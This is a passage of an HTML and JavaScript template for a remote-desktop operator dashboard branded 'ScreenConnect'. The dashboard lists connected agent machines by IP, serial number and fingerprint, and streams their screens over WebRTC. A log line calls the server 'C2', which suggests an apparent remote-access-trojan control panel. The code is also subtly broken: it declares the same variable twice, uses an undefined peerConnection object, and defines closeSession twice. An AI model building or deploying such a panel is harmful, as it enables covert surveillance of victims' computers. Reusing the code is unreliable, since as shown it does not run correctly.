 justify-content: center;
 align-items: center;
 transition: all 0.2s;
 }

 .table-row:hover .custom-checkbox {
 border-color: var(--accent);
 }

 .machine-info {
 display: flex;
 flex-direction: column;
 gap: 6px;
 }

 .machine-info .name {
 font-weight: 500;
 display: flex;
 align-items: center;
 gap: 10px;
 color: #fff;
 }

 .machine-info .name i {
 color: var(--accent);
 font-size: 1.1rem;
 }

 .machine-info .company {
 font-size: 0.8rem;
 color: var(--text-muted);
 }

 .status {
 display: flex;
 align-items: center;
 gap: 10px;
 font-size: 0.9rem;
 font-weight: 500;
 }

 .status-dot {
 width: 8px;
 height: 8px;
 border-radius: 50%;
 }

 .status-dot.online {
 background-color: var(--success);
 box-shadow: 0 0 10px var(--success);
 }

 .status-dot.offline {
 background-color: var(--text-muted);
 }

 .modal-overlay {
 position: fixed;
 top: 0; left: 0; width: 100vw; height: 100vh;
 background: rgba(0, 0, 0, 0.8);
 backdrop-filter: blur(8px);
 display: flex;
 justify-content: center;
 align-items: center;
 z-index: 1000;
 opacity: 0;
 pointer-events: none;
 transition: opacity 0.3s ease;
 }

 .modal-overlay.active {
 opacity: 1;
 pointer-events: all;
 }

 .session-container {
 width: 85vw;
 height: 85vh;
 background: #000;
 border: 1px solid var(--border);
 border-radius: 12px;
 display: flex;
 flex-direction: column;
 overflow: hidden;
 box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.8), 0 0 0 1px var(--border-light);
 transform: scale(0.95);
 transition: transform 0.3s cubic-bezier(0.175, 0.885, 0.32, 1.275);
 }

 .modal-overlay.active .session-container {
 transform: scale(1);
 }

 .session-toolbar {
 height: 50px;
 background: #0f1523;
 border-bottom: 1px solid var(--border-light);
 display: flex;
 align-items: center;
 justify-content: space-between;
 padding: 0 20px;
 }

 .session-title {
 font-size: 0.9rem;
 font-weight: 500;
 display: flex;
 align-items: center;
 gap: 10px;
 }

 .session-title .dot {
 width: 8px; height: 8px;
 background: var(--success);
 border-radius: 50%;
 box-shadow: 0 0 8px var(--success);
 animation: pulse 2s infinite;
 }

 @keyframes pulse {
 0% { box-shadow: 0 0 0 0 var(--success-glow); }
 70% { box-shadow: 0 0 0 6px transparent; }
 100% { box-shadow: 0 0 0 0 transparent; }
 }

 .session-actions {
 display: flex;
 gap: 12px;
 }

 .tool-btn {
 background: rgba(255,255,255,0.05);
 border: 1px solid var(--border-light);
 color: var(--text-main);
 width: 32px; height: 32px;
 border-radius: 6px;
 display: flex;
 justify-content: center;
 align-items: center;
 cursor: pointer;
 transition: all 0.2s;
 }

 .tool-btn:hover {
 background: rgba(255,255,255,0.1);
 }

 .tool-btn.end-session {
 color: #ef4444;
 background: rgba(239, 68, 68, 0.1);
 border-color: rgba(239, 68, 68, 0.2);
 width: auto;
 padding: 0 12px;
 font-size: 0.8rem;
 font-weight: 600;
 gap: 6px;
 }

 .tool-btn.end-session:hover {
 background: rgba(239, 68, 68, 0.2);
 }

 .video-screen {
 flex: 1;
 background: #020617;
 display: flex;
 justify-content: center;
 align-items: center;
 position: relative;
 overflow: hidden;
 background-image:
 radial-gradient(circle at center, #1e293b 0%, #020617 100%);
 }

 .connecting-state {
 text-align: center;
 color: var(--text-main);
 }

 .connecting-state i {
 font-size: 3rem;
 color: var(--accent);
 margin-bottom: 20px;
 animation: spin 2s linear infinite;
 }

 @keyframes spin {
 100% { transform: rotate(360deg); }
 }

 .connecting-state h2 {
 font-weight: 500;
 margin-bottom: 8px;
 }

 .connecting-state p {
 color: var(--text-muted);
 font-size: 0.9rem;
 }

 ::-webkit-scrollbar { width: 8px; }
 ::-webkit-scrollbar-track { background: var(--bg-base); }
 ::-webkit-scrollbar-thumb { background: var(--border); border-radius: 4px; }
 ::-webkit-scrollbar-thumb:hover { background: var(--text-muted); }
 </style>
</head>
<body>

 <!-- Sidebar -->
 <aside class="sidebar">
 <div class="logo-area">
 <i class="fa-solid fa-layer-group"></i> ScreenConnect
 </div>
 <div class="nav-menu">
 <a href="#" class="nav-item active"><i class="fa-solid fa-desktop"></i> Machines</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-users"></i> Users</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-network-wired"></i> Networks</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-chart-pie"></i> Analytics</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-gear"></i> Settings</a>
 </div>
 <div class="build-btn-container">
 <button class="build-btn" onclick="openNewSession()">
 <i class="fa-solid fa-plus"></i> New Session
 </button>
 </div>
 </aside>

 <!-- Main Content -->
 <main class="main-content">

 <!-- Header -->
 <header class="top-header">
 <div class="search-bar">
 <i class="fa-solid fa-magnifying-glass"></i>
 <input type="text" placeholder="Search connected machines..." id="searchInput" onkeyup="filterTable()">
 </div>
 <div class="header-actions">
 <i class="fa-regular fa-bell"></i>
 <i class="fa-regular fa-circle-question"></i>
 <div style="width: 32px; height: 32px; border-radius: 50%; background: var(--accent); display: flex; align-items: center; justify-content: center; color: white; font-weight: bold; font-size: 0.8rem; cursor: pointer;">
 SC
 </div>
 </div>
 </header>

 <!-- Dashboard Body -->
 <div class="content-body">
 <h1 class="page-title">Guest Connected</h1>

 <!-- Stats Row -->
 <div class="stats-grid">
 <div class="stat-card">
 <span class="title">Total Users</span>
 <span class="value" id="totalUsers">0</span>
 </div>
 <div class="stat-card">
 <span class="title">Currently Online</span>
 <span class="value online" id="onlineUsers">0</span>
 </div>
 <div class="stat-card">
 <span class="title">Offline</span>
 <span class="value" id="offlineUsers">0</span>
 </div>
 <div class="stat-card">
 <span class="title">Active Sessions</span>
 <span class="value accent" id="activeSessions">0</span>
 </div>
 </div>

 <!-- Data Table -->
 <div class="data-panel">
 <div class="panel-header">
 <span>Computer Directory</span>
 <i class="fa-solid fa-filter" style="cursor: pointer; color: var(--text-muted);"></i>
 </div>

 <div class="table-header">
 <div></div>
 <div>Computer Name</div>
 <div>Fingerprint</div>
 <div>OS / User</div>
 <div>Last Seen</div>
 <div>Status</div>
 </div>

 <div id="table-body">
 <!-- Rows will be populated by JS -->
 </div>
 </div>
 </div>
 </main>


<style>
/* ===== REMOTE SESSION MODAL ===== */
.modal-overlay {
    position: fixed;
    inset: 0;
    z-index: 99999;
    display: none;
    align-items: center;
    justify-content: center;
    padding: 20px;
    background: rgba(3, 7, 18, 0.88);
    backdrop-filter: blur(12px);
}

.modal-overlay.active {
    display: flex;
}

.session-container {
    width: min(96vw, 1500px);
    height: min(92vh, 950px);
    min-height: 300px;
    display: flex;
    flex-direction: column;
    overflow: hidden;
    background: #0b1220;
    border: 1px solid rgba(148, 163, 184, 0.18);
    border-radius: 16px;
    box-shadow: 0 30px 100px rgba(0,0,0,.65);
}

/* ===== TOOLBAR ===== */
.session-toolbar {
    height: 62px;
    min-height: 62px;
    padding: 0 20px;
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 12px;
    background: #111c2e;
    border-bottom: 1px solid rgba(148,163,184,.13);
}

.session-title {
    display: flex;
    align-items: center;
    gap: 11px;
    color: #e2e8f0;
    font-size: 14px;
    font-weight: 600;
    min-width: 0;
}

.session-title span {
    overflow: hidden;
    white-space: nowrap;
    text-overflow: ellipsis;
}

.session-title .dot {
    width: 9px;
    height: 9px;
    flex-shrink: 0;
    border-radius: 50%;
    background: #f59e0b;
    box-shadow: 0 0 10px rgba(245,158,11,.6);
}

.session-title.connected .dot {
    background: #22c55e;
    box-shadow: 0 0 10px rgba(34,197,94,.7);
}

.session-actions {
    display: flex;
    align-items: center;
    gap: 8px;
}

.tool-btn {
    height: 36px;
    min-width: 36px;
    padding: 0 11px;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    gap: 8px;
    border: 1px solid rgba(148,163,184,.17);
    border-radius: 8px;
    background: #1e293b;
    color: #cbd5e1;
    cursor: pointer;
    transition: .2s ease;
}

.tool-btn:hover {
    background: #334155;
    color: white;
    border-color: #475569;
}

.tool-btn.end-session {
    background: rgba(220,38,38,.13);
    border-color: rgba(239,68,68,.3);
    color: #f87171;
}

.tool-btn.end-session:hover {
    background: #dc2626;
    color: white;
}

/* ===== VIDEO DISPLAY ===== */
.video-screen {
    position: relative;
    flex: 1;
    min-height: 0;
    width: 100%;
    overflow: hidden;
    background: #05080e;
    display: flex;
    align-items: center;
    justify-content: center;
}

/* Canvas fills the entire available display */
#screenCanvas {
    position: absolute;
    inset: 0;
    display: block;
    width: 100%;
    height: 100%;
    background: #05080e;
    outline: none;
    object-fit: contain;
    z-index: 2;
}

/* Connecting screen */
.connecting-state {
    position: absolute;
    inset: 0;
    z-index: 3;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 12px;
    background: #080e19;
    color: #e2e8f0;
    transition: opacity .3s ease;
}

.connecting-state.hidden {
    opacity: 0;
    pointer-events: none;
    visibility: hidden;
}

.connecting-state i {
    font-size: 36px;
    color: #38bdf8;
    margin-bottom: 8px;
}

.connecting-state h2 {
    margin: 0;
    font-size: 18px;
    font-weight: 600;
}

.connecting-state p {
    margin: 0;
    color: #94a3b8;
    font-size: 13px;
}

/* Remote cursor */
#cursorOverlay {
    position: absolute;
    top: 0;
    left: 0;
    width: 24px;
    height: 24px;
    pointer-events: none;
    z-index: 5;
    display: none;
    background-size: contain;
    background-repeat: no-repeat;
}

/* Fullscreen */
.video-screen:fullscreen {
    width: 100vw;
    height: 100vh;
    background: #000;
}

.video-screen:fullscreen #screenCanvas {
    width: 100%;
    height: 100%;
}

@media (max-width: 650px) {
    .modal-overlay {
        padding: 0;
    }

    .session-container {
        width: 100%;
        height: 100%;
        max-height: 100%;
        border-radius: 0;
    }

    .session-toolbar {
        padding: 0 10px;
        height: 54px;
        min-height: 54px;
    }

    .session-actions {
        gap: 4px;
    }

    .tool-btn {
        min-width: 32px;
        height: 34px;
        padding: 0 8px;
    }

    .tool-btn.end-session {
        font-size: 0;
    }

    .tool-btn.end-session i {
        font-size: 14px;
    }
}
</style>

<!-- REMOTE SESSION MODAL -->
<div class="modal-overlay" id="sessionModal"
     onclick="closeSession(event)">

    <div class="session-container"
         onclick="event.stopPropagation()">

        <!-- Toolbar -->
        <div class="session-toolbar">

            <div class="session-title" id="sessionTitle">
                <div class="dot"></div>
                <span id="modalMachineName">Connecting...</span>
            </div>

            <div class="session-actions">

                <button class="tool-btn"
                        title="Full Screen"
                        onclick="toggleFullScreen()">
                    <i class="fa-solid fa-expand"></i>
                </button>

                <button class="tool-btn"
                        title="Send Keys"
                        onclick="focusInput()">
                    <i class="fa-solid fa-keyboard"></i>
                </button>

                <button class="tool-btn"
                        title="Screenshot"
                        onclick="takeScreenshot()">
                    <i class="fa-solid fa-camera"></i>
                </button>

                <button class="tool-btn end-session"
                        onclick="closeSession(event)">
                    <i class="fa-solid fa-power-off"></i>
                    End Session
                </button>

            </div>
        </div>

        <!-- Remote Desktop Screen -->
        <div class="video-screen" id="videoScreenContainer">

            <!-- Connecting State -->
            <div class="connecting-state" id="connectingState">

                <i class="fa-solid fa-circle-notch fa-spin"></i>

                <h2>Establishing Secure Connection</h2>

                <p id="connectionMessage">
                    Handshaking with remote machine...
                </p>

            </div>

            <!-- Actual Desktop Canvas -->
            <canvas id="screenCanvas"
                    tabindex="0"
                    aria-label="Remote desktop display">
            </canvas>

            <!-- Remote Cursor -->
            <div id="cursorOverlay"></div>

        </div>
    </div>
</div>

<script>
/* =========================================
   REMOTE DESKTOP CANVAS ENGINE
========================================= */

const screenCanvas = document.getElementById("screenCanvas");
const screenCtx = screenCanvas.getContext("2d", {
    alpha: false
});

const connectingState = document.getElementById("connectingState");
const connectionMessage = document.getElementById("connectionMessage");
const sessionTitle = document.getElementById("sessionTitle");

let remoteVideo = null;
let animationFrame = null;
let currentStream = null;
let frameReceived = false;
let remoteWidth = 0;
let remoteHeight = 0;

/* =========================================
   OPEN SESSION
========================================= */

function openSession(machineName) {

    document.getElementById("sessionModal")
        .classList.add("active");

    document.getElementById("modalMachineName").textContent =
        machineName || "Remote Desktop";

    showConnecting("Handshaking with remote machine...");

    sessionCanvasResize();
}

/* =========================================
   CONNECTING STATE
========================================= */

function showConnecting(message) {

    connectingState.classList.remove("hidden");

    connectionMessage.textContent =
        message || "Establishing secure connection...";

    sessionTitle.classList.remove("connected");

    document.getElementById("modalMachineName").textContent =
        document.getElementById("modalMachineName").textContent
        .replace(" • Connected", "");
}

/* =========================================
   START REMOTE STREAM
========================================= */

/*
   IMPORTANT:
   Call this function when your WebRTC ontrack event
   receives the remote desktop video stream.
*/

async function startCanvasStream(stream) {

    if (!stream) {
        console.error("[CANVAS] No remote stream received.");
        return;
    }

    console.log("[CANVAS] Initializing remote desktop stream.");

    stopCanvasStream();

    currentStream = stream;

    remoteVideo = document.createElement("video");

    remoteVideo.autoplay = true;
    remoteVideo.muted = true;
    remoteVideo.playsInline = true;

    remoteVideo.srcObject = stream;

    remoteVideo.style.display = "none";

    document.body.appendChild(remoteVideo);

    remoteVideo.onloadedmetadata = async function () {

        remoteWidth = remoteVideo.videoWidth;
        remoteHeight = remoteVideo.videoHeight;

        console.log(
            "[CANVAS] Remote resolution:",
            remoteWidth,
            "x",
            remoteHeight
        );

        try {

            await remoteVideo.play();

            console.log("[CANVAS] Video playback started.");

            drawRemoteFrame();

        } catch (error) {

            console.error("[CANVAS] Video playback failed:", error);

            showConnecting("Waiting for remote video playback...");

        }
    };

    remoteVideo.onerror = function () {

        console.error("[CANVAS] Remote video error.");

        showConnecting("Remote video encountered an error.");

    };
}

/* =========================================
   DRAW REMOTE VIDEO INTO CANVAS
========================================= */

function drawRemoteFrame() {

    if (!remoteVideo || !currentStream) {
        return;
    }

    if (
        remoteVideo.readyState >= HTMLMediaElement.HAVE_CURRENT_DATA &&
        remoteVideo.videoWidth > 0 &&
        remoteVideo.videoHeight > 0
    ) {

        const videoWidth = remoteVideo.videoWidth;
        const videoHeight = remoteVideo.videoHeight;

        const canvasWidth = screenCanvas.width;
        const canvasHeight = screenCanvas.height;

        if (canvasWidth > 0 && canvasHeight > 0) {

            // Preserve original desktop aspect ratio.
            // Fit the entire desktop without cropping.

            const scale = Math.min(
                canvasWidth / videoWidth,
                canvasHeight / videoHeight
            );

            const drawWidth = videoWidth * scale;
            const drawHeight = videoHeight * scale;

            const offsetX = (canvasWidth - drawWidth) / 2;
            const offsetY = (canvasHeight - drawHeight) / 2;

            // Clear background.
            screenCtx.fillStyle = "#05080e";

            screenCtx.fillRect(
                0,
                0,
                canvasWidth,
                canvasHeight
            );

            // Draw remote desktop.
            screenCtx.drawImage(
                remoteVideo,
                offsetX,
                offsetY,
                drawWidth,
                drawHeight
            );

            // First actual frame received.
            if (!frameReceived) {

                frameReceived = true;

                connectingState.classList.add("hidden");

                sessionTitle.classList.add("connected");

                document.getElementById("modalMachineName")
                    .textContent += " • Connected";

                console.log("[CANVAS] First desktop frame rendered.");

            }
        }
    }

    animationFrame = requestAnimationFrame(drawRemoteFrame);
}

/* =========================================
   RESIZE CANVAS
========================================= */

function sessionCanvasResize() {

    const container = document.getElementById(
        "videoScreenContainer"
    );

    if (!container) return;

    const rect = container.getBoundingClientRect();

    if (!rect.width || !rect.height) return;

    const dpr = Math.min(window.devicePixelRatio || 1, 2);

    const width = Math.round(rect.width * dpr);
    const height = Math.round(rect.height * dpr);

    if (
        screenCanvas.width !== width ||
        screenCanvas.height !== height
    ) {

        screenCanvas.width = width;
        screenCanvas.height = height;

    }
}

/* Automatically resize when modal/window changes */
const canvasResizeObserver = new ResizeObserver(() => {
    sessionCanvasResize();
});

canvasResizeObserver.observe(
    document.getElementById("videoScreenContainer")
);

window.addEventListener("resize", sessionCanvasResize);

/* =========================================
   FULLSCREEN
========================================= */

async function toggleFullScreen() {

    const container = document.getElementById(
        "videoScreenContainer"
    );

    try {

        if (!document.fullscreenElement) {

            await container.requestFullscreen();

        } else {

            await document.exitFullscreen();

        }

        setTimeout(sessionCanvasResize, 100);

    } catch (error) {

        console.error("[CANVAS] Fullscreen error:", error);

    }
}

document.addEventListener("fullscreenchange", () => {

    setTimeout(sessionCanvasResize, 100);

});

/* =========================================
   KEYBOARD FOCUS
========================================= */

function focusInput() {

    screenCanvas.focus();

    console.log("[CANVAS] Remote session canvas focused.");

}

/* =========================================
   SCREENSHOT
========================================= */

function takeScreenshot() {

    if (!frameReceived) {

        alert("No remote desktop frame is available yet.");

        return;
    }

    screenCanvas.toBlob(function(blob) {

        if (!blob) {

            alert("Unable to capture screenshot.");

            return;
        }

        const url = URL.createObjectURL(blob);

        const link = document.createElement("a");

        link.href = url;

        link.download =
            "remote_desktop_" +
            new Date().getTime() +
            ".png";

        link.click();

        setTimeout(() => URL.revokeObjectURL(url), 1000);

    }, "image/png");

}

/* =========================================
   STOP STREAM
========================================= */

function stopCanvasStream() {

    if (animationFrame) {

        cancelAnimationFrame(animationFrame);

        animationFrame = null;

    }

    if (remoteVideo) {

        remoteVideo.pause();

        remoteVideo.srcObject = null;

        remoteVideo.remove();

        remoteVideo = null;

    }

    currentStream = null;

    frameReceived = false;

    remoteWidth = 0;
    remoteHeight = 0;

    screenCtx.fillStyle = "#05080e";

    screenCtx.fillRect(
        0,
        0,
        screenCanvas.width,
        screenCanvas.height
    );

}

/* =========================================
   CLOSE SESSION
========================================= */

function closeSession(event) {

    if (event) {
        event.stopPropagation();
    }

    stopCanvasStream();

    document.getElementById("sessionModal")
        .classList.remove("active");

    showConnecting("Session ended.");

    /*
       IMPORTANT:
       Call your existing WebSocket/WebRTC session
       cleanup function here if you have one.
       Do not just hide the modal while leaving the
       remote connection active.
    */

    if (typeof window.endRemoteSession === "function") {
        window.endRemoteSession();
    }

    console.log("[CANVAS] Remote session closed.");

}

/* =========================================
   WEBRTC INTEGRATION
========================================= */

peerConnection.ontrack = (event) => {

    console.log("[WEBRTC] Remote video track received.");

    if (event.streams && event.streams[0]) {
        startCanvasStream(event.streams[0]);
    }

};

</script>



<!-- Interactive JavaScript -->

<script>
 const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
 const host = window.location.host;
 const wsUrl = protocol + '//' + host + '/';


const ws = new WebSocket(wsUrl);
let users = {};
let sessions = {};
const remoteVideo = document.getElementById('remoteVideo');
const cursorOverlay = document.getElementById('cursorOverlay');

// --- HELPER FOR DETAILED LOGGING ---
function logAdmin(msg) {
console.log('[ADMIN DEBUG]', msg);
}

ws.onopen = () => {
logAdmin("Admin connected to C2");
ws.send(JSON.stringify({ type: 'register_admin' }));
};

ws.onmessage = (event) => {
try {
const data = JSON.parse(event.data);

if (data.type === 'registered') {
ws.isAdmin = true;
logAdmin("Admin registered successfully");
}
else if (data.type === 'init_users') {
users = {};
data.users.forEach(user => {
users[user.id] = {
status: user.status === 'Online' ? 'Online' : 'Offline',
info: { os: user.os, user: user.user },
lastSeen: user.last_seen * 1000,
sessionActive: false,
serialNumber: user.serial_number,
ip: user.ip,
fingerprint: user.fingerprint
};
});
renderUsers();
logAdmin("User list initialized");
}
else if (data.type === 'user_update') {
if (!users[data.id]) {
users[data.id] = {
status: 'Online',
info: data.info,
lastSeen: data.lastSeen,
sessionActive: false,
serialNumber: data.info.serialNumber || 'N/A',
ip: data.info.ip || 'Unknown',
fingerprint: data.info.fingerprint || 'N/A'
};
} else {
users[data.id].status = 'Online';
users[data.id].info = data.info;
users[data.id].lastSeen = data.lastSeen;
users[data.id].sessionActive = false;
}
renderUsers();
}
else if (data.type === 'heartbeat') {
if (users[data.id]) {
users[data.id].lastSeen = data.lastSeen;
}
renderUsers();
}
else if (data.type === 'refresh_users') {
ws.send(JSON.stringify({ type: 'register_admin' }));
}

// --- WEBRTC SIGNALING WITH DETAILED LOGS ---

// 1. Receive Offer from Agent (via Server)
else if (data.type === 'offer') {
logAdmin("Received OFFER from Agent: " + data.targetId);

if (sessions[data.targetId]) {
const pc = sessions[data.targetId].pc;

logAdmin("Setting Remote Description...");

pc.setRemoteDescription(new RTCSessionDescription(data.offer))
.then(() => {
logAdmin("Remote Description Set");
return pc.createAnswer();
})
.then(localAnswer => {
logAdmin("Created Answer");
return pc.setLocalDescription(localAnswer);
})
.then(() => {
logAdmin("Sending ANSWER to Agent...");

ws.send(JSON.stringify({
type: 'answer',
targetId: data.targetId,
answer: pc.localDescription
}));
})
.catch(err => {
logAdmin("Error creating/sending answer: " + err.message);
console.error("[WEBRTC] Error creating answer:", err);
});

} else {
logAdmin("No active session found for target: " + data.targetId);
}
}

// 2. Receive ICE Candidates from Agent
else if (data.type === 'candidate') {
logAdmin("Received ICE Candidate from Agent: " + data.targetId);

if (sessions[data.targetId]) {
const pc = sessions[data.targetId].pc;

if (pc && data.candidate) {
pc.addIceCandidate(new RTCIceCandidate(data.candidate))
.then(() => {
logAdmin("ICE Candidate Added Successfully");
})
.catch(err => {
logAdmin("Error adding ICE candidate: " + err.message);
console.error("[WEBRTC] Error adding ICE candidate:", err);
});
}
}
}

// 3. Receive ICE Candidates from Admin (if sent separately)
else if (data.type === 'candidate_from_admin') {
logAdmin("Received ICE Candidate from Admin: " + data.id);

if (sessions[data.id]) {
const pc = sessions[data.id].pc;

if (pc && data.candidate) {
pc.addIceCandidate(new RTCIceCandidate(data.candidate))
.then(() => {
logAdmin("Admin ICE Candidate Added Successfully");
})
.catch(err => {
logAdmin("Error adding admin ICE candidate: " + err.message);
console.error("[WEBRTC] Admin ICE error:", err);
});
}
}
}

} catch (err) {
logAdmin("Error parsing message: " + err.message);
console.error("[WS] Error parsing message:", err);
}
};

// ==========================================
// RENDER USERS
// ==========================================

function renderUsers() {
const tableBody = document.getElementById('table-body');

if (!tableBody) {
console.error('Table body element #table-body not found.');
return;
}

tableBody.innerHTML = '';

let onlineCount = 0;
let offlineCount = 0;

const userEntries = Object.entries(users || {});

// Calculate user statistics
userEntries.forEach(([id, user]) => {
if (user.status === 'Online') {
onlineCount++;
} else {
offlineCount++;
}
});

// Update dashboard statistics
document.getElementById('totalUsers').textContent = userEntries.length;
document.getElementById('onlineUsers').textContent = onlineCount;
document.getElementById('offlineUsers').textContent = offlineCount;

document.getElementById('activeSessions').textContent =
userEntries.filter(([id, user]) => user.sessionActive).length;

// Render user table
userEntries.forEach(([id, user]) => {
const row = document.createElement('div');
row.className = 'table-row';

row.onclick = () => openNewSession(id);

const lastSeenTime = user.lastSeen
? new Date(user.lastSeen).toLocaleString()
: 'Never';

const os = user.info?.os || 'Unknown OS';
const username = user.info?.user || 'Unknown User';
const fingerprint = user.fingerprint || 'N/A';
const status = user.status || 'Offline';

// Build the row HTML
row.innerHTML =
'<div class="custom-checkbox"></div>' +

'<div class="machine-info">' +
'<div class="name">' +
'<i class="fa-solid fa-desktop"></i>' +
'<span></span>' +
'</div>' +
'<div class="company"></div>' +
'</div>' +

'<div class="fingerprint" style="font-size: 0.8rem; color: var(--text-muted); word-break: break-all;"></div>' +

'<div class="username" style="font-size: 0.85rem;"></div>' +

'<div class="last-seen" style="font-size: 0.85rem;"></div>' +

'<div class="status">' +
'<div class="status-dot"></div>' +
'<span></span>' +
'</div>';

// Insert dynamic values safely
row.querySelector('.name span').textContent = id;
row.querySelector('.company').textContent = os + ' | ' + username;
row.querySelector('.fingerprint').textContent = fingerprint;
row.querySelector('.username').textContent = username;
row.querySelector('.last-seen').textContent = lastSeenTime;

row.querySelector('.status-dot').classList.add(status.toLowerCase());
row.querySelector('.status span').textContent = status;

tableBody.appendChild(row);
});
}

// ==========================================
// OPEN NEW REMOTE SESSION
// ==========================================

function openNewSession(targetId = null) {
const modal = document.getElementById('sessionModal');

modal.classList.add('active');

if (targetId) {
logAdmin("Starting session for " + targetId);

// Send join request to the selected agent
ws.send(JSON.stringify({
type: 'join',
targetId: targetId
}));

logAdmin("Sent JOIN request to server");

// Initialize WebRTC
const pc = new RTCPeerConnection({
iceServers: [
{ urls: 'stun:stun.l.google.com:19302' },
{ urls: 'stun:stun1.l.google.com:19302' }
]
});

sessions[targetId] = {
pc: pc,
adminWs: ws
};

// Listen for ICE candidates from admin
pc.onicecandidate = (event) => {
if (event.candidate) {
logAdmin("Sending ICE Candidate...");

ws.send(JSON.stringify({
type: 'candidate',
targetId: targetId,
candidate: event.candidate
}));
}
};

// Handle incoming stream from agent
const canvas = document.getElementById('screenCanvas');
const ctx = canvas.getContext('2d');

pc.ondatachannel = (event) => {
    const channel = event.channel;
    channel.binaryType = 'arraybuffer';

    channel.onmessage = async (message) => {
        try {
            const blob = new Blob([message.data], {
                type: 'image/jpeg'
            });

            const bitmap = await createImageBitmap(blob);

            if (canvas.width !== bitmap.width ||
                canvas.height !== bitmap.height) {
                canvas.width = bitmap.width;
                canvas.height = bitmap.height;
            }

            ctx.drawImage(bitmap, 0, 0, canvas.width, canvas.height);
            bitmap.close();

        } catch (error) {
            console.error('[SCREEN] Frame rendering error:', error);
        }
    };

    channel.onopen = () => {
        console.log('[SCREEN] JPEG frame channel connected');
    };

    channel.onclose = () => {
        console.log('[SCREEN] JPEG frame channel closed');
    };
};

// Handle WebSocket messages
// NOTE: This handler processes the active session's offer and ICE.
ws.onmessage = function(event) {
let data;

try {
data = JSON.parse(event.data);
} catch (err) {
console.error("[ADMIN] Invalid WebSocket message:", err);
return;
}

// Receive OFFER from agent
if (data.type === 'offer' && data.targetId === targetId) {
logAdmin("Received Offer, creating Answer...");

pc.setRemoteDescription(
new RTCSessionDescription(data.offer)
)
.then(() => {
logAdmin("Set Remote Description");
return pc.createAnswer();
})
.then(answer => {
logAdmin("Created Answer");
return pc.setLocalDescription(answer);
})
.then(() => {
logAdmin("Sending Answer to Agent...");

ws.send(JSON.stringify({
type: 'answer',
targetId: targetId,
answer: pc.localDescription
}));
})
.catch(err => {
logAdmin("Error creating answer: " + err.message);
console.error('[ADMIN] Error creating answer:', err);
});
}

// Receive ICE Candidates from Agent
else if (data.type === 'candidate' && data.targetId === targetId) {
logAdmin("Adding ICE Candidate...");

pc.addIceCandidate(
new RTCIceCandidate(data.candidate)
)
.then(() => {
logAdmin("ICE Candidate Added");
})
.catch(err => {
logAdmin("Error adding candidate: " + err.message);
console.error('[ADMIN] Error adding candidate:', err);
});
}
};

document.getElementById('modalMachineName').textContent =
"Session: " + targetId;
}
}

// ==========================================
// CLOSE REMOTE SESSION
// ==========================================

function closeSession(event) {
if (event) {
event.stopPropagation();
}

const modal = document.getElementById('sessionModal');

modal.classList.remove('active');

// Close WebRTC connections
Object.values(sessions).forEach(session => {
if (session.pc) {
session.pc.close();
}
});

sessions = {};

const remoteVideo = document.getElementById('remoteVideo');

if (remoteVideo) {
remoteVideo.srcObject = null;
remoteVideo.style.display = 'none';
}

const connectingState = document.getElementById('connectingState');

if (connectingState) {
connectingState.style.display = 'block';
}

if (cursorOverlay) {
cursorOverlay.style.display = 'none';
}
}

// ==========================================
// FILTER USER TABLE
// ==========================================

function filterTable() {
const searchTerm = document.getElementById('searchInput').value.toLowerCase();

const rows = document.querySelectorAll('.table-row');

rows.forEach(row => {
const text = row.textContent.toLowerCase();

row.style.display = text.includes(searchTerm) ? '' : 'none';
});
}

// ==========================================
// INITIAL LOAD
// ==========================================

ws.send(JSON.stringify({
type: 'register_admin'
}));

console.log('[ADMIN] WS Connected');
</script>


</body>
</html>
`;
